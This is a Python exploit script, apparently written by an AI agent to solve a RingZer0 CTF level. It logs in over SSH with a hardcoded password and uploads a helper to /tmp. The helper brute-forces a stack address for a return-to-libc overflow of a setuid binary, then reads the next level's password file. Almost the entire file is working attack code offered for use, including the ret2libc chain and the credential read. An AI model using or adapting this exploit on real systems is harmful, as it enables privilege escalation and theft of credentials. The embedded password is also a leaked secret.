#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10080
LEVEL3_PASSWORD = os.environ.get("LEVEL3_PASSWORD", "b130hOOfGftXUfmRZlgD")
NONCE = os.environ.get("VERIFY_NONCE", "manual")

REMOTE = r'''#!/usr/bin/python2
import os
import re
import struct
import subprocess
import sys
import time

nonce = os.environ.get("VERIFY_NONCE", "manual")
SYSTEM = 0xb7e24040
EXIT = 0xb7e16990

def p32(x):
    return struct.pack("<I", x)

cmd = "printf L3NONCE:%s;cat /home/level4/.pass #" % nonce
arg2 = cmd + ("C" * (128 - len(cmd)))

def run(addr):
    # concat(buf, buf2, buf1): first 256 bytes are arg2+arg1, then strcat
    # appends arg1 again. Saved EIP is buf+268, so the ret chain starts at
    # offset 12 in the appended arg1.
    chain = p32(SYSTEM) + p32(EXIT) + p32(addr)
    if "\x00" in chain:
        return ""
    arg1 = "A" * 12 + chain + ("B" * (128 - 24))
    p = subprocess.Popen(["/levels/level3", arg1, arg2], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    t = time.time()
    while p.poll() is None and time.time() - t < 0.7:
        time.sleep(0.01)
    if p.poll() is None:
        try:
            p.kill()
        except Exception:
            pass
    out, err = p.communicate()
    return out + "\n" + err

print("LOCAL_NONCE:%s" % nonce)
for i, addr in enumerate(range(0xbffff900, 0xbffffd00, 4)):
    text = run(addr)
    if "L3NONCE:%s" % nonce in text:
        print("FOUND_ADDR=%#x" % addr)
        sys.stdout.write(text)
        m = re.search(r"(?m)^([A-Za-z0-9]{16,64})\s*$", text)
        if m:
            print("PASSWORD:%s" % m.group(1))
            sys.exit(0)
        m = re.search(r"FLAG-[A-Za-z0-9_{}()@!#$%^&*+=:;,.?/|~`'\"<>\\\[\]-]+", text)
        if m:
            print("FLAG:%s" % m.group(0))
            sys.exit(0)
    if i % 128 == 0:
        print("PROGRESS addr=%#x" % addr)
        sys.stdout.flush()
print("NO_PASSWORD")
sys.exit(1)
'''


def main():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username="level3", password=LEVEL3_PASSWORD, timeout=12)
    path = "/tmp/codex_l3_runner_%d.py" % int(time.time())
    cmd = "cat > %s <<'PY'\n%s\nPY\nVERIFY_NONCE=%s /usr/bin/python2 %s; rc=$?; rm -f %s; exit $rc" % (
        path,
        REMOTE,
        NONCE,
        path,
        path,
    )
    _, stdout, stderr = c.exec_command(cmd, timeout=120)
    out = stdout.read().decode("latin-1", "replace")
    err = stderr.read().decode("latin-1", "replace")
    rc = stdout.channel.recv_exit_status()
    print(out, end="" if out.endswith("\n") else "\n")
    if err:
        print("STDERR:")
        print(err, end="" if err.endswith("\n") else "\n")
    print("RC:%d" % rc)
    c.close()
    return rc


if __name__ == "__main__":
    sys.exit(main())
